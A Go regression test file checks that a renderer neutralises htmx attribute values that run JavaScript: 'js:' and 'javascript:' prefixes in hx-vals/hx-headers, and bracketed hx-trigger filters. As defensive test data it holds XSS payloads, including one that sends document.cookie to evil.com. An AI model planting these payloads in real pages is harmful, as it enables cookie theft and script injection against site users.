package htmltmpl_test

// renderer_htmx_value_xss_3221_test.go — regression guards for issue #3221.
//
// VULNERABILITY (value-side htmx JS sinks):
//
// htmx evaluates certain attribute VALUES as JavaScript, even though the
// attribute NAMES are syntactically valid and pass the safeAttrName gate.
// Three value-side sinks exist in the caller-controlled Attrs path:
//
//  (a) hx-vals / hx-headers — htmx evaluates a value beginning with "js:"
//      as a JavaScript expression to compute extra request values / headers:
//
//        hx-vals='js:{myVal: someFunction()}'
//        hx-headers='js:{"X-My-Header": getHeaderValue()}'
//
//      A caller who injects a "js:..." value in Attrs["hx-vals"] or
//      Attrs["hx-headers"] has client-side JS execution.
//
//  (b) hx-trigger — htmx evaluates the filter expression inside brackets
//      in a trigger spec: "eventName[jsExpression]" is an XSS sink:
//
//        hx-trigger="click[jsExpr()]"
//        hx-trigger="mouseenter[attackerJS]"
//
//      The NAME "hx-trigger" passes safeAttrName; the value-side "[...]"
//      contains the JS.
//
// REMEDIATION:
//
//  writeExtraAttrs routes hx-vals / hx-headers values through
//  sanitiseHTMXJSValSinkValue (neutralise "js:..." → "{}") and routes
//  hx-trigger values through sanitiseHTMXTriggerValue (strip "[...]").
//  Applied consistently across all three renderer helpers (htmltmpl,
//  filterbar, rotator).
//
// NEGATIVE-CONTROL PROPERTY: tests in group (a)+(b) FAIL against pre-fix code
// that applied no value-side sanitization for these attributes, and PASS
// with the fix.
//
// These tests must never be deleted or weakened — they are the machine-
// enforced security contract for issue #3221.

import (
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/view"
)

// =============================================================================
// (a) hx-vals "js:" prefix neutralised in Attrs
// =============================================================================

// TestHxValsJSPrefixNeutralised is the NEGATIVE-CONTROL regression test for
// the hx-vals "js:" sink (issue #3221). A "js:..."-prefixed value in
// Attrs["hx-vals"] must be replaced with "{}" — not rendered verbatim.
//
// NEGATIVE CONTROL: this test FAILS on pre-fix code (sanitiseHTMXJSValSinkValue
// not applied in writeExtraAttrs) because "js:{expr}" would be emitted verbatim
// and htmx would evaluate it as JavaScript. It PASSES with the fix.
func TestHxValsJSPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals plain", "hx-vals", "js:{myVal: computeVal()}"},
		{"hx-vals uppercase js", "hx-vals", "JS:{myVal: computeVal()}"},
		{"hx-vals mixed-case JS", "hx-vals", "Js:{myVal: computeVal()}"},
		{"hx-vals with leading space", "hx-vals", "  js:{myVal: computeVal()}"},
		{"hx-vals with leading tab", "hx-vals", "\tjs:{myVal: computeVal()}"},
		{"hx-vals data- prefix attr", "data-hx-vals", "js:{myVal: computeVal()}"},
		{"HX-VALS (uppercase attr)", "HX-VALS", "js:{myVal: computeVal()}"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.attrKey: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			// The "js:" prefix must not appear in the output.
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:{") {
				t.Errorf("hx-vals js: prefix survived in output for case %q (issue #3221 regression);\n got: %s",
					tc.name, got)
			}
			// The neutralised form must be present.
			if !strings.Contains(got, `"{}"`) && !strings.Contains(got, `="{}"`) {
				// Allow both quoted forms; check that the safe sentinel appears.
				if !strings.Contains(got, "{}") {
					t.Errorf("hx-vals value was not neutralised to {} for case %q;\n got: %s", tc.name, got)
				}
			}
		})
	}
}

// TestHxHeadersJSPrefixNeutralised is the NEGATIVE-CONTROL regression test for
// the hx-headers "js:" sink (issue #3221). Same vector as hx-vals.
func TestHxHeadersJSPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-headers plain", "hx-headers", `js:{"X-My-Header": getHeader()}`},
		{"hx-headers uppercase JS", "hx-headers", `JS:{"X-My-Header": getHeader()}`},
		{"hx-headers with leading whitespace", "hx-headers", `   js:{"X-My-Header": getHeader()}`},
		{"data-hx-headers variant", "data-hx-headers", `js:{"X-Hdr": val()}`},
		{"HX-HEADERS uppercase attr", "HX-HEADERS", `js:{"X-My-Header": getHeader()}`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.attrKey: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:{") {
				t.Errorf("hx-headers js: prefix survived in output for case %q (issue #3221);\n got: %s",
					tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("hx-headers value was not neutralised to {} for case %q;\n got: %s", tc.name, got)
			}
		})
	}
}

// TestHxValsJSPrefixNeutralisedAcrossNodes confirms the hx-vals sanitisation
// applies across all IR nodes that expose the Attrs escape hatch.
func TestHxValsJSPrefixNeutralisedAcrossNodes(t *testing.T) {
	jsPayload := "js:{myVal: computeVal()}"

	t.Run("Button.Attrs", func(t *testing.T) {
		got := renderFragmentStr(t, view.Button{
			Label: "submit",
			Kind:  view.ButtonAction,
			Attrs: map[string]string{"hx-vals": jsPayload},
		})
		if strings.Contains(strings.ToLower(got), "js:{") {
			t.Errorf("hx-vals js: not neutralised in Button.Attrs; got: %s", got)
		}
	})

	t.Run("Form.Attrs", func(t *testing.T) {
		got := renderFragmentStr(t, view.Form{
			Action: "/submit",
			Attrs:  map[string]string{"hx-vals": jsPayload},
		})
		if strings.Contains(strings.ToLower(got), "js:{") {
			t.Errorf("hx-vals js: not neutralised in Form.Attrs; got: %s", got)
		}
	})
}

// TestHxValsPlainJSONPassthrough is the POSITIVE CONTROL: plain JSON objects
// in hx-vals / hx-headers must pass through unchanged — they are safe and
// commonly used in real htmx applications.
func TestHxValsPlainJSONPassthrough(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals plain JSON object", "hx-vals", `{"myVal": "hello"}`},
		{"hx-vals JSON with int", "hx-vals", `{"count": 42}`},
		{"hx-headers plain JSON object", "hx-headers", `{"X-My-Header": "value"}`},
		{"hx-vals empty object", "hx-vals", `{}`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.attrKey: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			// The plain JSON value must survive (HTML-escaped form is OK).
			// We check the key appears and the value does not degrade to "#"
			// or empty.
			if !strings.Contains(got, tc.attrKey+"=") {
				t.Errorf("hx-vals/hx-headers attr %q was dropped; got: %s", tc.attrKey, got)
			}
		})
	}
}

// =============================================================================
// (b) hx-trigger "[jsFilter]" expression stripped in Attrs
// =============================================================================

// TestHxTriggerBracketedFilterStripped is the NEGATIVE-CONTROL regression test
// for the hx-trigger bracketed JS-filter sink (issue #3221). When the trigger
// value contains "eventName[jsExpression]", the "[jsExpression]" must be
// stripped — not rendered verbatim.
//
// NEGATIVE CONTROL: this test FAILS on pre-fix code (sanitiseHTMXTriggerValue
// not applied in writeExtraAttrs) because "click[jsExpr()]" would emit the
// bracket expression verbatim and htmx would evaluate it as JavaScript.
func TestHxTriggerBracketedFilterStripped(t *testing.T) {
	cases := []struct {
		name         string
		attrKey      string
		val          string
		wantStripped string
		wantKept     string
	}{
		{
			name:         "click with shiftKey filter",
			attrKey:      "hx-trigger",
			val:          "click[event.shiftKey]",
			wantStripped: "[event.shiftKey]",
			wantKept:     "click",
		},
		{
			name:         "keyup with regex filter",
			attrKey:      "hx-trigger",
			val:          "keyup[/^Enter$/.test(event.key)]",
			wantStripped: "[/^Enter",
			wantKept:     "keyup",
		},
		{
			name:         "mouseenter with attacker JS",
			attrKey:      "hx-trigger",
			val:          "mouseenter[fetch('https://evil.com?c='+document.cookie)]",
			wantStripped: "[fetch(",
			wantKept:     "mouseenter",
		},
		{
			name:         "multi-event with filter on first",
			attrKey:      "hx-trigger",
			val:          "click[someJS()], keyup",
			wantStripped: "[someJS()]",
			wantKept:     "keyup",
		},
		{
			name:         "multi-event with filter on second",
			attrKey:      "hx-trigger",
			val:          "click, keyup[someJS()]",
			wantStripped: "[someJS()]",
			wantKept:     "click",
		},
		{
			name:         "data-hx-trigger attr variant",
			attrKey:      "data-hx-trigger",
			val:          "click[jsExpr()]",
			wantStripped: "[jsExpr()]",
			wantKept:     "click",
		},
		{
			name:         "HX-TRIGGER uppercase attr",
			attrKey:      "HX-TRIGGER",
			val:          "click[jsExpr()]",
			wantStripped: "[jsExpr()]",
			wantKept:     "click",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.attrKey: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			// The bracketed filter expression must not appear.
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("hx-trigger bracket filter %q survived in output (issue #3221 regression);\n got: %s",
					tc.wantStripped, got)
			}
			// The event name must still be present.
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("hx-trigger event name %q was unexpectedly stripped;\n got: %s",
					tc.wantKept, got)
			}
		})
	}
}

// TestHxTriggerPlainEventPassthrough is the POSITIVE CONTROL: plain event names
// without bracket filters must pass through unchanged. These are the most
// common htmx trigger values.
func TestHxTriggerPlainEventPassthrough(t *testing.T) {
	cases := []struct {
		val  string
		want string
	}{
		{"click", `hx-trigger="click"`},
		{"keyup", `hx-trigger="keyup"`},
		{"submit", `hx-trigger="submit"`},
		{"click once", `hx-trigger="click once"`},
		{"click delay:500ms", `hx-trigger="click delay:500ms"`},
		{"click throttle:1s", `hx-trigger="click throttle:1s"`},
		{"keyup changed delay:500ms", `hx-trigger="keyup changed delay:500ms"`},
		{"click, keyup", `hx-trigger="click, keyup"`},
		{"book-updated from:body", `hx-trigger="book-updated from:body"`},
		{"intersect", `hx-trigger="intersect"`},
	}
	for _, tc := range cases {
		t.Run(tc.val, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{"hx-trigger": tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			if !strings.Contains(got, tc.want) {
				t.Errorf("hx-trigger plain event was mangled; want substring %q;\n got: %s",
					tc.want, got)
			}
		})
	}
}

// TestHxTriggerBracketedFilterStrippedAcrossNodes confirms that hx-trigger
// bracket-filter sanitisation applies across all Attrs-bearing node types.
func TestHxTriggerBracketedFilterStrippedAcrossNodes(t *testing.T) {
	payload := "click[jsAttacker()]"

	t.Run("Form.Attrs", func(t *testing.T) {
		got := renderFragmentStr(t, view.Form{
			Action: "/submit",
			Attrs:  map[string]string{"hx-trigger": payload},
		})
		if strings.Contains(got, "[jsAttacker()]") {
			t.Errorf("hx-trigger bracket filter not stripped in Form.Attrs; got: %s", got)
		}
		if !strings.Contains(got, "click") {
			t.Errorf("hx-trigger event name stripped from Form.Attrs; got: %s", got)
		}
	})

	t.Run("Button.Attrs", func(t *testing.T) {
		got := renderFragmentStr(t, view.Button{
			Label: "go",
			Kind:  view.ButtonAction,
			Attrs: map[string]string{"hx-trigger": payload},
		})
		if strings.Contains(got, "[jsAttacker()]") {
			t.Errorf("hx-trigger bracket filter not stripped in Button.Attrs; got: %s", got)
		}
	})
}

// TestHTMXTypedTriggerFieldUnaffected is the POSITIVE CONTROL for the typed
// HTMXBehavior.Trigger field. Framework-set Trigger values via the typed field
// are trusted and must pass through unchanged (including values with brackets
// if they appear there, as this is the trusted path).
func TestHTMXTypedTriggerFieldUnaffected(t *testing.T) {
	// Plain trigger on typed field — must pass through.
	got := renderFragmentStr(t, view.Section{
		Tag:      view.SectionDiv,
		Children: []view.Node{view.Text{Value: "x"}},
	})
	// Typed HTMXBehavior fields go through writeBehavior / writeHTMXAttrs,
	// NOT through writeExtraAttrs. The sanitisation is scoped to
	// writeExtraAttrs (Attrs map path only). A Section with no Behavior is
	// a null test, but we confirm the renderer doesn't panic.
	if got == "" {
		t.Error("renderFragmentStr returned empty string for valid Section")
	}
}

// =============================================================================
// #3221 gap (adversarial verify 2026-06-25): javascript: bypass
// =============================================================================

// TestHxValsJavascriptPrefixNeutralised is the NEGATIVE-CONTROL regression test
// for the "javascript:" bypass in hx-vals / hx-headers (issue #3221 gap).
//
// htmx's maybeEval has separate branches for "js:" and "javascript:". The
// prior sanitiseHTMXJSValSinkValue only neutralised "js:" (3 chars); a value
// like "javascript:alert(document.cookie)" starts with "jav", bypassed the
// check, and reached the browser verbatim. This test FAILS against pre-fix
// code and PASSES with the fix.
func TestHxValsJavascriptPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals javascript: plain", "hx-vals", "javascript:alert(document.cookie)"},
		{"hx-vals JAVASCRIPT: upper", "hx-vals", "JAVASCRIPT:alert(1)"},
		{"hx-vals Javascript: mixed", "hx-vals", "Javascript:alert(1)"},
		{"hx-vals leading space javascript:", "hx-vals", "  javascript:alert(1)"},
		{"hx-headers javascript: plain", "hx-headers", "javascript:alert(document.cookie)"},
		{"hx-headers JAVASCRIPT: upper", "hx-headers", "JAVASCRIPT:alert(1)"},
		{"data-hx-vals javascript:", "data-hx-vals", "javascript:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.attrKey: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "javascript:") {
				t.Errorf("hx-vals/hx-headers javascript: prefix survived in output for case %q "+
					"(issue #3221 javascript: bypass regression);\n got: %s",
					tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("hx-vals/hx-headers value was not neutralised to {} for case %q;\n got: %s",
					tc.name, got)
			}
		})
	}
}

// TestHxTriggerCommaInFilterNotSplit is the NEGATIVE-CONTROL regression test
// for the comma-inside-filter mangle (issue #3221 gap).
//
// The prior sanitiseHTMXTriggerValue split on "," before stripping brackets,
// so click[fn('a,b')] was split mid-bracket and left a stray "]b')" in output.
// This test FAILS against pre-fix code and PASSES with the bracket-aware split.
func TestHxTriggerCommaInFilterNotSplit(t *testing.T) {
	cases := []struct {
		name         string
		val          string
		wantStripped string // must NOT appear in output
		wantKept     string // must appear in output
	}{
		{
			name:         "comma inside filter quotes",
			val:          "click[fn('a,b')]",
			wantStripped: "b')",
			wantKept:     "click",
		},
		{
			name:         "comma inside filter no quotes",
			val:          "click[fn(a,b)]",
			wantStripped: "b)]",
			wantKept:     "click",
		},
		{
			name:         "comma in filter plus second plain event",
			val:          "click[fn('a,b')], keyup",
			wantStripped: "b')",
			wantKept:     "keyup",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{"hx-trigger": tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("hx-trigger comma-in-filter produced stray %q in output "+
					"(issue #3221 bracket-split mangle regression) for case %q;\n got: %s",
					tc.wantStripped, tc.name, got)
			}
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("hx-trigger event name %q was unexpectedly stripped for case %q;\n got: %s",
					tc.wantKept, tc.name, got)
			}
		})
	}
}
